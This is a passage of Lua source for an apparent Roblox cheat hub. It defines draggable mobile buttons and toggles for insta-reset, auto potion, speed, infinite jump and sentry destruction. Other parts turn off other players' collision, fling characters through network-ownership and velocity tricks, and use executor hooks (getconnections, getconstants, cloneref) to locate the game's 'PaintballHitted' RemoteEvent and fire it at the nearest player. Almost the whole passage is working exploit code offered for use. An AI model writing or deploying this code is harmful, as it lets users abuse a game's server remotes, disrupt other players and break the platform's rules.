	mbUnlockBtnRef.ZIndex = 17
	Instance.new("UICorner", mbUnlockBtn).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", mbUnlockBtn).Color = Color3.fromRGB(49, 49, 49)

	function updateMobLockButtons()
		if tbl2.mobileButtonsLocked then
			local mbLockBtnRef = mbLockBtn
			mbLockBtnRef.BackgroundColor3 = color1
			mbLockBtnRef.TextColor3 = color3
			local mbUnlockBtnRef = mbUnlockBtn
			mbUnlockBtnRef.BackgroundColor3 = color
			mbUnlockBtnRef.TextColor3 = color2
		else
			local mbUnlockBtnRef1 = mbUnlockBtn
			mbUnlockBtnRef1.BackgroundColor3 = color1
			mbUnlockBtnRef1.TextColor3 = color3
			local mbLockBtnRef1 = mbLockBtn
			mbLockBtnRef1.BackgroundColor3 = color
			mbLockBtnRef1.TextColor3 = color2
		end
	end

	function refreshMobileButtonsVisible()
		local applyMobBtnVisibleRef = applyMobBtnVisible
		applyMobBtnVisibleRef("INSTAREST", tbl2.instaRestView)
		applyMobBtnVisibleRef("AUTOPOTION", tbl2.autoPotionView)
		applyMobBtnVisibleRef("DROP", tbl2.dropView)
		applyMobBtnVisibleRef("SPAMLASER", tbl2.spamLaserView)
		applyMobBtnVisibleRef("SPAMPAITBALL", tbl2.spamPaitballView)

		if mbGroup then
			mbGroup.Visible = tbl2.mobileButtonsEnabled == true
		end
	end

	mbSwitchBtn.MouseButton1Click:Connect(function()
		tbl2.mobileButtonsEnabled = not tbl2.mobileButtonsEnabled
		setSwitchVisual(mbSwitch, mbKnob, tbl2.mobileButtonsEnabled)
		refreshMobileButtonsVisible()
		func16()
	end)
	mbLockBtn.MouseButton1Click:Connect(function()
		tbl2.mobileButtonsLocked = true
		updateMobLockButtons()
		func16()
	end)
	mbUnlockBtn.MouseButton1Click:Connect(function()
		tbl2.mobileButtonsLocked = false
		updateMobLockButtons()
		func16()
	end)
	local slvKnobRef = slvKnob
	local slvSwitchBtnRef = slvSwitchBtn
	slSwitch = slvSwitch
	slKnob = slvKnobRef
	slSwitchBtn = slvSwitchBtnRef
	local spvKnobRef = spvKnob
	local spvSwitchBtnRef = spvSwitchBtn
	spSwitch = spvSwitch
	spKnob = spvKnobRef
	spSwitchBtn = spvSwitchBtnRef
	local color4 = Color3.fromRGB(49, 49, 49)
	local color5 = Color3.fromRGB(73, 73, 73)
	local color6 = Color3.fromRGB(0, 0, 0)
	local color7 = Color3.fromRGB(149, 149, 149)
	local color8 = Color3.fromRGB(106, 106, 106)
	local color9 = Color3.fromRGB(255, 255, 255)
	local color10 = Color3.fromRGB(220, 220, 220)
	mobileButtons = Instance.new("Frame", filthyHubInstaReset)
	mobileButtons.Name = "MobileButtons"
	mobileButtons.Size = UDim2.new(1, 0, 1, 0)
	mobileButtons.Position = UDim2.new(0, 0, 0, 0)
	mobileButtons.BackgroundTransparency = 1
	mobileButtons.BorderSizePixel = 0
	mobileButtons.Active = false
	mobileButtons.ZIndex = 100
	mobBtnRefs = {}

	function applyMobBtnVisible(arg1, arg2)
		local v1 = mobBtnRefs[arg1]
		if v1 then
			v1.Visible = tbl2.mobileButtonsEnabled == true and arg2 == "button"
		end
	end

	instaResetCooldown = false
	DROP_ACTIVE_TIME = 0.85
	dropFxEnabled = false
	dropConns = {}
	dropActiveTimer = nil
	dropBusy = false

	function stopDropEffect()
		dropFxEnabled = false
		tbl2.dropEnabled = false

		for _, dropConn in ipairs(dropConns) do
			if typeof(dropConn) == "RBXScriptConnection" then
				pcall(function()
					dropConn:Disconnect()
				end)
			end
		end

		dropConns = {}

		if dropActiveTimer then
			pcall(function()
				task.cancel(dropActiveTimer)
			end)
			dropActiveTimer = nil
		end

		pcall(function()
			local Character = LocalPlayer.Character
			if Character then
				local Humanoid = Character:FindFirstChildOfClass("Humanoid")
				local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

				if Humanoid then
					Humanoid.PlatformStand = false
					Humanoid.Sit = false

					if
						Humanoid.Health > 0
							and Humanoid:GetState() ~= Enum.HumanoidStateType.Freefall
					then
						pcall(function()
							Humanoid:ChangeState(Enum.HumanoidStateType.Running)
						end)
					end
				end

				if HumanoidRootPart then
					HumanoidRootPart.Anchored = false
					HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(
						HumanoidRootPart.AssemblyLinearVelocity.X,
						math.min(HumanoidRootPart.AssemblyLinearVelocity.Y, 50),
						HumanoidRootPart.AssemblyLinearVelocity.Z
					)
				end
			end
		end)
		pcall(function()
			if setSwitchVisual and drSwitch and drKnob then
				setSwitchVisual(drSwitch, drKnob, tbl2.dropEnabled)
			end
		end)
		dropBusy = false
	end

	function toggleDrop()
		if dropFxEnabled then
			stopDropEffect()
			return
		end

		if dropBusy then
			stopDropEffect()
			return
		end

		dropBusy = true
		dropFxEnabled = true
		tbl2.dropEnabled = true
		pcall(function()
			if setSwitchVisual and drSwitch and drKnob then
				setSwitchVisual(drSwitch, drKnob, tbl2.dropEnabled)
			end
		end)
		local connection = RunService.Stepped:Connect(function()
			if not dropFxEnabled then
				return
			end
			for _, player in ipairs(Players:GetPlayers()) do
				if player ~= LocalPlayer and player.Character then
					for _, child in ipairs(player.Character:GetChildren()) do
						if child:IsA("BasePart") then
							child.CanCollide = false
						end
					end
				end
			end
		end)
		table.insert(dropConns, connection)
		task.spawn(function()
			local v1 = tick() + (DROP_ACTIVE_TIME or 3)

			while dropFxEnabled and tick() < v1 do
				RunService.Heartbeat:Wait()
				local Character = LocalPlayer.Character
				local v2 = Character and Character:FindFirstChild("HumanoidRootPart")

				if v2 then
					local Velocity = v2.Velocity
					v2.Velocity = Velocity * 10000 + Vector3.new(0, 10000, 0)
					RunService.RenderStepped:Wait()

					if v2 and v2.Parent then
						v2.Velocity = Velocity
					end

					RunService.Stepped:Wait()

					if v2 and v2.Parent then
						v2.Velocity = Velocity + Vector3.new(0, 0.1, 0)
					end
				else
					RunService.Heartbeat:Wait()
				end
			end

			stopDropEffect()
		end)
	end

	function useGiantPotion()
		local Character = LocalPlayer.Character

		if not Character then
			return
		end

		if not Character:FindFirstChildOfClass("Humanoid") then
			return
		end

		local GiantPotion
		local Backpack = LocalPlayer:FindFirstChild("Backpack")

		if Backpack then
			GiantPotion = Backpack:FindFirstChild("Giant Potion")
		end

		GiantPotion = GiantPotion or Character:FindFirstChild("Giant Potion")

		if GiantPotion then
			if GiantPotion.Parent ~= Character then
				GiantPotion.Parent = Character
			end

			task.wait()
			GiantPotion:Activate()
			task.wait()

			if Backpack and GiantPotion.Parent == Character then
				GiantPotion.Parent = Backpack
			end
		end
	end

	function performReset()
		if instaResetCooldown then
			return
		end

		instaResetCooldown = true
		local Character = LocalPlayer.Character

		if not Character then
			instaResetCooldown = false
			return
		end

		local Humanoid = Character:FindFirstChildOfClass("Humanoid")
		local v1 =
			Character:FindFirstChild("HumanoidRootPart") or Character:FindFirstChild("UpperTorso")

		if not v1 then
			instaResetCooldown = false
			return
		end

		local CurrentCamera = workspace.CurrentCamera

		if CurrentCamera then
			CurrentCamera.CameraType = Enum.CameraType.Scriptable
			CurrentCamera.CFrame = CFrame.new(
				-337.938599,
				-0.585044861,
				106.739204,
				0.133411571,
				-0.379638135,
				0.915465117,
				0,
				0.923722506,
				0.383062422,
				-0.991060734,
				-0.0511049591,
				0.123235278
			)
			CurrentCamera.Focus = CFrame.new(
				-349.381927,
				-5.37332535,
				105.198761,
				1,
				0,
				0,
				0,
				1,
				0,
				0,
				0,
				1
			)
			task.delay(
				0.1,
				function()
					if CurrentCamera then
						CurrentCamera.CameraType = Enum.CameraType.Custom
						CurrentCamera.CameraSubject = Humanoid
					end
				end
			)
		end

		if Humanoid then
			Humanoid.BreakJointsOnDeath = true
			Humanoid.PlatformStand = true
			Humanoid:ChangeState(Enum.HumanoidStateType.Physics)
		end

		v1.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
		v1.AssemblyLinearVelocity = Vector3.new(0, 1000000, 0)
		task.delay(
			0.5,
			function()
				instaResetCooldown = false
			end
		)
	end

	function func43(text, arg2, arg3, arg4)
		local v1 = -232 + arg2 * 110
		local v2 = arg3 * 56
		local v3 = tostring(text):gsub("%s+", "")
		local frame = Instance.new("Frame", mobileButtons)
		frame.Name = v3
		frame.Size = UDim2.new(0, 102, 0, 48)
		frame.Position = UDim2.new(1, v1, 0.32, v2)
		frame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		frame.BorderSizePixel = 0
		frame.Active = true
		frame.ZIndex = 200
		Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 11)
		func36(
			frame,
			{Color3.fromRGB(9, 9, 9), Color3.fromRGB(5, 5, 5), Color3.fromRGB(2, 2, 2)},
			110
		)
		local uiStroke = Instance.new("UIStroke", frame)
		uiStroke.Color = color4
		uiStroke.Thickness = 1.2
		local textButton = Instance.new("TextButton", frame)
		textButton.Size = UDim2.new(1, -4, 1, -4)
		textButton.Position = UDim2.new(0, 2, 0, 2)
		textButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		textButton.Text = text
		textButton.TextColor3 = color6
		textButton.Font = Enum.Font.GothamBlack
		textButton.TextSize = 9
		textButton.TextWrapped = true
		textButton.BorderSizePixel = 0
		textButton.AutoButtonColor = false
		textButton.ZIndex = 202
		Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 8)
		func36(textButton, {color7, color8}, 135)
		local uiScale = Instance.new("UIScale")
		uiScale.Scale = 1
		uiScale.Parent = frame

		local function func(arg1)
			TweenService:Create(
				uiScale,
				TweenInfo.new(0.1, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
				{Scale = arg1 or 0.92}
			)
				:Play()
			task.delay(
				0.1,
				function()
					TweenService:Create(
						uiScale,
						TweenInfo.new(0.18, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
						{Scale = 1}
					)
						:Play()
				end
			)
		end

		local v4 = tbl2.mobBtnPos and tbl2.mobBtnPos[v3]

		if type(v4) == "table" and v4.xs ~= nil and v4.xo ~= nil then
			frame.Position = UDim2.new(v4.xs, v4.xo, v4.ys or 0, v4.yo or 0)
		end

		local flag
		local Position
		local Position1
		local flag1
		local v5

		local function func1()
			if flag and flag1 then
				tbl2.mobBtnPos = tbl2.mobBtnPos or {}

				tbl2.mobBtnPos[v3] = {
					xs = frame.Position.X.Scale,
					xo = frame.Position.X.Offset,
					ys = frame.Position.Y.Scale,
					yo = frame.Position.Y.Offset
				}

				func16()
			end

			flag = false
			v5 = nil
		end

		local function func2(arg1)
			if not flag or not Position or not Position1 then
				return
			end

			local v1 = arg1 - Position

			if math.abs(v1.X) > 3 or math.abs(v1.Y) > 3 then
				flag1 = true
			end

			frame.Position = UDim2.new(
				Position1.X.Scale,
				Position1.X.Offset + v1.X,
				Position1.Y.Scale,
				Position1.Y.Offset + v1.Y
			)
		end

		local function func3(arg1)
			if tbl2.mobileButtonsLocked then
				return
			end

			if flag then
				return
			end

			if
				arg1.UserInputType == Enum.UserInputType.MouseButton1
					or arg1.UserInputType == Enum.UserInputType.Touch
			then
				flag = true
				flag1 = false
				v5 = arg1.UserInputType
				Position = arg1.Position
				Position1 = frame.Position

				if arg1.UserInputType == Enum.UserInputType.Touch then
					local connection
					connection = arg1.Changed:Connect(function()
						if arg1.UserInputState == Enum.UserInputState.Change then
							func2(arg1.Position)
						elseif
							arg1.UserInputState == Enum.UserInputState.End
								or arg1.UserInputState == Enum.UserInputState.Cancel
						then
							if connection then
								connection:Disconnect()
							end
							func1()
						end
					end)
				end
			end
		end

		frame.InputBegan:Connect(func3)
		textButton.InputBegan:Connect(func3)
		UserInputService.InputChanged:Connect(function(input)
			if not flag then
				return
			end

			if v5 ~= Enum.UserInputType.MouseButton1 then
				return
			end

			if input.UserInputType == Enum.UserInputType.MouseMovement then
				func2(input.Position)
			end
		end)
		UserInputService.InputEnded:Connect(function(input)
			if not flag then
				return
			end
			if
				v5 == Enum.UserInputType.MouseButton1
					and input.UserInputType == Enum.UserInputType.MouseButton1
			then
				func1()
			end
		end)
		textButton.MouseButton1Click:Connect(function()
			if tbl2.mobileButtonsLocked then
				flag1 = false
				flag = false
			end

			if flag1 then
				return
			end

			func(0.88)
			func36(textButton, {color9, color10}, 135)
			TweenService:Create(uiStroke, TweenInfo.new(0.1), {Color = color5}):Play()
			task.delay(
				0.15,
				function()
					func36(textButton, {color7, color8}, 135)
					TweenService:Create(uiStroke, TweenInfo.new(0.2), {Color = color4}):Play()
				end
			)

			if arg4 then
				arg4()
			end
		end)
		mobBtnRefs[v3] = frame
		return frame
	end
end

func43(
	"INSTA REST",
	0,
	0,
	function()
		tbl2.instaRestEnabled = not tbl2.instaRestEnabled
		setSwitchVisual(irSwitch, irKnob, tbl2.instaRestEnabled)
		func16()
		performReset()
	end
)
func43(
	"AUTO POTION",
	1,
	0,
	function()
		tbl2.autoPotionEnabled = not tbl2.autoPotionEnabled
		setSwitchVisual(apSwitch, apKnob, tbl2.autoPotionEnabled)
		func16()
		task.spawn(useGiantPotion)
	end
)
func43(
	"DROP",
	0,
	1,
	function()
		toggleDrop()
	end
)
func43(
	"SPAM LASER",
	1,
	1,
	function()
		setSpamLaser(not St.spamLaser)
		local setSwitchVisualRef = setSwitchVisual
		setSwitchVisualRef(slvSwitch, slvKnob, tbl2.spamLaserEnabled)
		setSwitchVisualRef(slSwitch, slKnob, tbl2.spamLaserEnabled)
	end
)
func43(
	"SPAM PAITBALL",
	0,
	2,
	function()
		setSpamPaint(not St.spamPaint)
	end
)
local applyMobBtnVisibleRef = applyMobBtnVisible
applyMobBtnVisibleRef("INSTAREST", tbl2.instaRestView)
applyMobBtnVisibleRef("AUTOPOTION", tbl2.autoPotionView)
applyMobBtnVisibleRef("DROP", tbl2.dropView)
applyMobBtnVisibleRef("SPAMLASER", tbl2.spamLaserView)
applyMobBtnVisibleRef("SPAMPAITBALL", tbl2.spamPaitballView)

if mobileButtons then
	mobileButtons.Visible = tbl2.mobileButtonsEnabled == true
end

local function func44(arg1, arg2, arg3)
	if arg3 == "button" then
		arg1.BackgroundColor3 = color1
		arg1.TextColor3 = color3
		arg2.BackgroundColor3 = color
		arg2.TextColor3 = color2
	else
		arg2.BackgroundColor3 = color1
		arg2.TextColor3 = color3
		arg1.BackgroundColor3 = color
		arg1.TextColor3 = color2
	end
end

func44(irBtnMode, irManMode, tbl2.instaRestView)
func44(apBtnMode, apManMode, tbl2.autoPotionView)
func44(drBtnMode, drManMode, tbl2.dropView)
func44(slvBtnMode, slvManMode, tbl2.spamLaserView)
func44(spvBtnMode, spvManMode, tbl2.spamPaitballView)
local setSwitchVisualRef = setSwitchVisual
setSwitchVisualRef(irSwitch, irKnob, tbl2.instaRestEnabled, true)
setSwitchVisualRef(apSwitch, apKnob, tbl2.autoPotionEnabled, true)
setSwitchVisualRef(drSwitch, drKnob, tbl2.dropEnabled, true)
setSwitchVisualRef(slvSwitch, slvKnob, tbl2.spamLaserEnabled, true)
setSwitchVisualRef(spvSwitch, spvKnob, tbl2.spamPaintEnabled, true)
irSwitchBtn.MouseButton1Click:Connect(function()
	tbl2.instaRestEnabled = not tbl2.instaRestEnabled
	setSwitchVisual(irSwitch, irKnob, tbl2.instaRestEnabled)
	func16()
end)
apSwitchBtn.MouseButton1Click:Connect(function()
	tbl2.autoPotionEnabled = not tbl2.autoPotionEnabled
	setSwitchVisual(apSwitch, apKnob, tbl2.autoPotionEnabled)
	func16()
end)
drSwitchBtn.MouseButton1Click:Connect(function()
	toggleDrop()
end)
slvSwitchBtn.MouseButton1Click:Connect(function()
	setSpamLaser(not St.spamLaser)
	local setSwitchVisualRef = setSwitchVisual
	setSwitchVisualRef(slvSwitch, slvKnob, tbl2.spamLaserEnabled)
	setSwitchVisualRef(slSwitch, slKnob, tbl2.spamLaserEnabled)
end)
spvSwitchBtn.MouseButton1Click:Connect(function()
	setSpamPaint(not St.spamPaint)
end)
irBtnMode.MouseButton1Click:Connect(function()
	tbl2.instaRestView = "button"
	func44(irBtnMode, irManMode, tbl2.instaRestView)
	applyMobBtnVisible("INSTAREST", tbl2.instaRestView)
	func16()
end)
irManMode.MouseButton1Click:Connect(function()
	tbl2.instaRestView = "manual"
	func44(irBtnMode, irManMode, tbl2.instaRestView)
	applyMobBtnVisible("INSTAREST", tbl2.instaRestView)
	func16()
end)
apBtnMode.MouseButton1Click:Connect(function()
	tbl2.autoPotionView = "button"
	func44(apBtnMode, apManMode, tbl2.autoPotionView)
	applyMobBtnVisible("AUTOPOTION", tbl2.autoPotionView)
	func16()
end)
apManMode.MouseButton1Click:Connect(function()
	tbl2.autoPotionView = "manual"
	func44(apBtnMode, apManMode, tbl2.autoPotionView)
	applyMobBtnVisible("AUTOPOTION", tbl2.autoPotionView)
	func16()
end)
drBtnMode.MouseButton1Click:Connect(function()
	tbl2.dropView = "button"
	func44(drBtnMode, drManMode, tbl2.dropView)
	applyMobBtnVisible("DROP", tbl2.dropView)
	func16()
end)
drManMode.MouseButton1Click:Connect(function()
	tbl2.dropView = "manual"
	func44(drBtnMode, drManMode, tbl2.dropView)
	applyMobBtnVisible("DROP", tbl2.dropView)
	func16()
end)
slvBtnMode.MouseButton1Click:Connect(function()
	tbl2.spamLaserView = "button"
	func44(slvBtnMode, slvManMode, tbl2.spamLaserView)
	applyMobBtnVisible("SPAMLASER", tbl2.spamLaserView)
	func16()
end)
slvManMode.MouseButton1Click:Connect(function()
	tbl2.spamLaserView = "manual"
	func44(slvBtnMode, slvManMode, tbl2.spamLaserView)
	applyMobBtnVisible("SPAMLASER", tbl2.spamLaserView)
	func16()
end)
spvBtnMode.MouseButton1Click:Connect(function()
	tbl2.spamPaitballView = "button"
	func44(spvBtnMode, spvManMode, tbl2.spamPaitballView)
	applyMobBtnVisible("SPAMPAITBALL", tbl2.spamPaitballView)
	func16()
end)
spvManMode.MouseButton1Click:Connect(function()
	tbl2.spamPaitballView = "manual"
	func44(spvBtnMode, spvManMode, tbl2.spamPaitballView)
	applyMobBtnVisible("SPAMPAITBALL", tbl2.spamPaitballView)
	func16()
end)
local setSwitchVisualRef1 = setSwitchVisual
setSwitchVisualRef1(v4, v5, flag4, true)
setSwitchVisualRef1(v8, v9, flag3, true)
setSwitchVisualRef1(v13, v14, flag5, true)
setSwitchVisualRef1(v35, v36, flag6, true)
setSwitchVisualRef1(v42, v43, flag7, true)
setSwitchVisualRef1(v49, v50, flag8, true)
setSwitchVisualRef1(ragSwitch, ragKnob, tbl2.antiRagdollEnabled, true)
setSwitchVisualRef1(gumSwitch, gumKnob, tbl2.antiGummyEnabled, true)
setSwitchVisualRef1(paintSwitch, paintKnob, tbl2.antiPaintEnabled, true)
setSwitchVisualRef1(boogieSwitch, boogieKnob, tbl2.antiBoogieEnabled, true)
setSwitchVisualRef1(mbSwitch, mbKnob, tbl2.mobileButtonsEnabled, true)
pcall(updateMobLockButtons)
local setSwitchVisualRef2 = setSwitchVisual
setSwitchVisualRef2(slSwitch, slKnob, tbl2.spamLaserEnabled, true)
setSwitchVisualRef2(spSwitch, spKnob, tbl2.spamPaintEnabled, true)
setSwitchVisualRef2(nsSwitch, nsKnob, tbl2.normalSpeedEnabled, true)
setSwitchVisualRef2(carrySwitch, carryKnob, tbl2.carrySpeedEnabled, true)
setSwitchVisualRef2(fovSwitch, fovKnob, tbl2.fovEnabled, true)
setSwitchVisualRef2(sentrySwitch, sentryKnob, tbl2.destroySentry, true)
setSwitchVisualRef2(jumpSwitch, jumpKnob, tbl2.infJumpEnabled, true)
func42()
pcall(updateJumpButtons)

if flag5 then
	func4()
end

if flag6 then
	func7()
end

if flag7 then
	func15()
end

if flag8 then
	func12(LocalPlayer.Character, true)
end

if tbl2.antiRagdollEnabled then
	setAntiRagdoll(true)
end

if tbl2.antiGummyEnabled then
	setAntiGummy(true)
end

if tbl2.antiPaintEnabled then
	setAntiPaint(true)
end

if tbl2.antiBoogieEnabled then
	setAntiBoogie(true)
end

if tbl2.spamLaserEnabled then
	setSpamLaser(true)
end

if tbl2.spamPaintEnabled then
	setSpamPaint(true)
end

if tbl2.carrySpeedEnabled then
	tbl2.normalSpeedEnabled = false
	setCarrySpeedOn(true)
	setNormalSpeedOn(false)
else
	tbl2.normalSpeedEnabled = true
	tbl2.carrySpeedEnabled = false
	setNormalSpeedOn(true)
	setCarrySpeedOn(false)
end

local setSwitchVisualRef3 = setSwitchVisual
setSwitchVisualRef3(nsSwitch, nsKnob, tbl2.normalSpeedEnabled, true)
setSwitchVisualRef3(carrySwitch, carryKnob, tbl2.carrySpeedEnabled, true)

if tbl2.fovEnabled then
	setFovOn(true)
end

if tbl2.destroySentry then
	setDestroySentry(true)
end

if tbl2.infJumpEnabled then
	setInfJump(true)
end

pcall(updateJumpButtons)
Players.PlayerAdded:Connect(function(player)
	player.CharacterAdded:Connect(function(character)
		task.wait(0.2)
		if flag7 then
			func14(player, character)
		end
	end)
end)

for _, player in ipairs(Players:GetPlayers()) do
	if player ~= LocalPlayer then
		player.CharacterAdded:Connect(function(character)
			task.wait(0.2)
			if flag7 then
				func14(player, character)
			end
		end)
	end
end

textButton1.MouseButton1Click:Connect(function()
	flag2 = not flag2

	if flag2 then
		frame2.Visible = false
		frame5.Visible = true
		textLabel.Text = tbl.HubName
		textLabel1.Text = "Configuración"
	else
		frame2.Visible = true
		frame5.Visible = false
		textLabel.Text = tbl.HubName
		textLabel1.Text = tbl.SubTitle
	end

	if not flag1 then
		TweenService:Create(
			squircleBorderWrap,
			TweenInfo.new(0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
			{Size = UDim2.new(0, 220, 0, (func39()))}
		)
			:Play()
	end
end)
textButton4.Activated:Connect(function()
	func36(textButton4, {Color3.fromRGB(255, 255, 255), Color3.fromRGB(196, 196, 196)}, 135)
	task.delay(
		0.15,
		function()
			func36(textButton4, {Color3.fromRGB(149, 149, 149), Color3.fromRGB(106, 106, 106)}, 135)
		end
	)
	collectWebRopes()
	func20()
	func35()

	if not v77 or not v77.Parent then
		return
	end

	pcall(function()
		v77:SetNetworkOwner(LocalPlayer)
		local Humanoid = v77.Parent:FindFirstChild("Humanoid")

		if Humanoid then
			Humanoid.PlatformStand = true
			Humanoid:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, false)
		end
	end)

	if v78 then
		v78:Disconnect()
		v78 = nil
	end

	v78 = RunService.Heartbeat:Connect(function()
		func20()
		if v77 and v77.Parent then
			func19(true)
			local v1 = math.random() > 0.5 and 500 or -650
			local linearVelocity = Instance.new("LinearVelocity")
			linearVelocity.MaxForce = Vector3.new(0, math.huge, 0)
			linearVelocity.VectorVelocity = Vector3.new(0, v1, 0)
			linearVelocity.Attachment0 =
				v77:FindFirstChild("RootAttachment") or Instance.new("Attachment", v77)
			linearVelocity.Parent = v77
			Debris:AddItem(linearVelocity, 0.025)
			local v2 = v77
			v2.CFrame = v2.CFrame + Vector3.new(0, v1 * 0.015, 0)
		else
			func19(false)
			func21()

			if v78 then
				v78:Disconnect()
				v78 = nil
			end

			func34()
		end
	end)
end)
textButton3.MouseButton1Click:Connect(function()
	if flag then
		flag = false
		textButton3.Text = v76 and "[ " .. v76.Name .. " ]" or "[ NONE ]"
		return
	end

	flag = true
	textButton3.Text = "[ ... ]"
end)
local tbl12 = {}
tbl12[Enum.KeyCode.W] = true
tbl12[Enum.KeyCode.A] = true
tbl12[Enum.KeyCode.S] = true
tbl12[Enum.KeyCode.D] = true
tbl12[Enum.KeyCode.Space] = true
tbl12[Enum.KeyCode.Return] = true
tbl12[Enum.KeyCode.Slash] = true
tbl12[Enum.KeyCode.Escape] = true
tbl12[Enum.KeyCode.Unknown] = true
UserInputService.InputBegan:Connect(function(input, gameProcessed)
	if flag then
		if input.UserInputType == Enum.UserInputType.Keyboard then
			if input.KeyCode == Enum.KeyCode.Escape then
				flag = false
				textButton3.Text = v76 and "[ " .. v76.Name .. " ]" or "[ NONE ]"
				return
			end
			if not tbl12[input.KeyCode] then
				v76 = input.KeyCode
				flag = false
				textButton3.Text = "[ " .. v76.Name .. " ]"
				func16()
			end
		elseif
			input.UserInputType == Enum.UserInputType.Touch
				or input.UserInputType == Enum.UserInputType.MouseButton1
		then
			task.delay(
				0.1,
				function()
					if flag then
						flag = false
						textButton3.Text = v76 and "[ " .. v76.Name .. " ]" or "[ NONE ]"
					end
				end
			)
		end
		return
	end
	if gameProcessed then
		return
	end
end)
textButton.MouseButton1Click:Connect(function()
	flag1 = not flag1
	TweenService:Create(
		squircleBorderWrap,
		TweenInfo.new(0.3, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
		{Size = UDim2.new(0, 220, 0, (func39()))}
	)
		:Play()
	frame1.Visible = not flag1
	textButton.Text = flag1 and "+" or "−"
end)
textButton2.MouseButton1Click:Connect(function()
	pcall(function()
		local XYRONCartelPos1 = workspace:FindFirstChild("XYRONCartelPos1")

		if XYRONCartelPos1 then
			XYRONCartelPos1:Destroy()
		end

		local XYRONCartelPos2 = workspace:FindFirstChild("XYRONCartelPos2")

		if XYRONCartelPos2 then
			XYRONCartelPos2:Destroy()
		end
	end)
	if filthyHubInstaReset then
		filthyHubInstaReset:Destroy()
	end
end)
LocalPlayer.CharacterAdded:Connect(function(character)
	Character = character
	v1 = character:WaitForChild("Humanoid")
	v2 = character:WaitForChild("HumanoidRootPart")
	func31()

	if v78 then
		v78:Disconnect()
		v78 = nil
	end

	task.spawn(function()
		local HumanoidRootPart = character:WaitForChild("HumanoidRootPart", 5)

		if HumanoidRootPart then
			HumanoidRootPart.Anchored = false
			HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
			HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
		end

		func21()

		if flag8 then
			task.wait(0.2)
			func12(character, true)
		end
	end)
	local Humanoid = character:WaitForChild("Humanoid", 5)

	if Humanoid then
		Humanoid.Died:Connect(function()
			if v78 then
				v78:Disconnect()
				v78 = nil
			end

			func19(false)
			func21()
			func31()
		end)
	end

	func37(character)
end)
func37(LocalPlayer.Character)
local LocalPlayer1 = Players.LocalPlayer
local v85
local v86
local connection2
local connection3
local v73 =
	cloneref
		or function(arg1)
			return arg1
		end
local v74 =
	clonefunction
		or function(arg1)
			return arg1
		end
local v75 = debug and debug.getconstants or getconstants

local function func45(arg1)
	local v1 = arg1 or 100

	if
		not LocalPlayer1.Character or not LocalPlayer1.Character:FindFirstChild("HumanoidRootPart")
	then
		return nil
	end

	local Position = LocalPlayer1.Character.HumanoidRootPart.Position
	local playerRef
	local v2 = v1

	for _, player in ipairs(Players:GetPlayers()) do
		if player ~= LocalPlayer1 and player.Character then
			local Humanoid = player.Character:FindFirstChildOfClass("Humanoid")
			local HumanoidRootPart = player.Character:FindFirstChild("HumanoidRootPart")

			if HumanoidRootPart and Humanoid and Humanoid.Health > 0 then
				local Magnitude = (HumanoidRootPart.Position - Position).Magnitude
				if Magnitude < v2 then
					v2 = Magnitude
					playerRef = player
				end
			end
		end
	end

	return playerRef
end

local function func46(arg1)
	if not arg1 or not v85 or not v86 then
		return
	end
	pcall(function()
		v86(v85, arg1.Position, arg1)
	end)
end

local function func47(arg1)
	if not arg1 or not v85 or not v86 then
		return
	end

	local Character = LocalPlayer1.Character
	local Backpack = LocalPlayer1:FindFirstChild("Backpack")
	local v1 =
		Backpack and Backpack:FindFirstChild("Web Slinger")
			or Character and Character:FindFirstChild("Web Slinger")

	if v1 and v1:FindFirstChild("Handle") then
		pcall(function()
			local new = Vector3.new
			local X = arg1.Position.X
			v86(v85, new(X, arg1.Position.Y, arg1.Position.Z), arg1, v1.Handle)
		end)
	end
end

local function func48()
	local Character = LocalPlayer1.Character
	local Backpack = LocalPlayer1:FindFirstChild("Backpack")
	local v1 =
		Backpack and Backpack:FindFirstChild("Laser Cape")
			or Character and Character:FindFirstChild("Laser Cape")

	if not v1 then
		return
	end

	if connection2 then
		pcall(function()
			connection2:Disconnect()
		end)
	end

	connection2 = v1.Activated:Connect(function()
		local v1 = func45(100)
		if v1 and v1.Character then
			local HumanoidRootPart = v1.Character:FindFirstChild("HumanoidRootPart")
			if HumanoidRootPart then
				func46(HumanoidRootPart)
			end
		end
	end)
end

local function func49()
	local Character = LocalPlayer1.Character
	local Backpack = LocalPlayer1:FindFirstChild("Backpack")
	local v1 =
		Backpack and Backpack:FindFirstChild("Web Slinger")
			or Character and Character:FindFirstChild("Web Slinger")

	if not v1 then
		return
	end

	if connection3 then
		pcall(function()
			connection3:Disconnect()
		end)
	end

	connection3 = v1.Activated:Connect(function()
		local v1 = func45(100)
		if v1 and v1.Character then
			local HumanoidRootPart = v1.Character:FindFirstChild("HumanoidRootPart")
			if HumanoidRootPart then
				func47(HumanoidRootPart)
			end
		end
	end)
end

local function func50()
	pcall(func48)
	pcall(func49)
end

task.spawn(function()
	local Packages = ReplicatedStorage:FindFirstChild("Packages")

	if not Packages then
		return
	end

	local Net = Packages:FindFirstChild("Net")

	if not Net then
		return
	end

	local function func()
		if v85 then
			return true
		end

		if not (getconnections and v75) then
			return false
		end

		local flag = false

		for _, child in ipairs(Net:GetChildren()) do
			if child:IsA("RemoteEvent") then
				local ok, result = pcall(getconnections, child.OnClientEvent)
				if ok and type(result) == "table" then
					for _, v1 in ipairs(result) do
						if v1 and type(v1.Function) == "function" then
							local ok1, result1 = pcall(v75, v1.Function)
							if ok1 and type(result1) == "table" then
								for _, v2 in ipairs(result1) do
									if v2 == "PaintballHitted" then
										v85 = v73(child)
										v86 = v74(v85.FireServer)
										flag = true
										break
									end
								end
							end
						end
						if flag then
							if v85 then
								func50()
								return true
							end
							return false
						end
					end
				end
			end
			if flag then
				break
			end
		end

		if v85 then
			func50()
			return true
		end

		return false
	end

	if not func() then
		Net.ChildAdded:Connect(function()
			if not v85 then
				task.defer(func)
			end
		end)
	end
end)
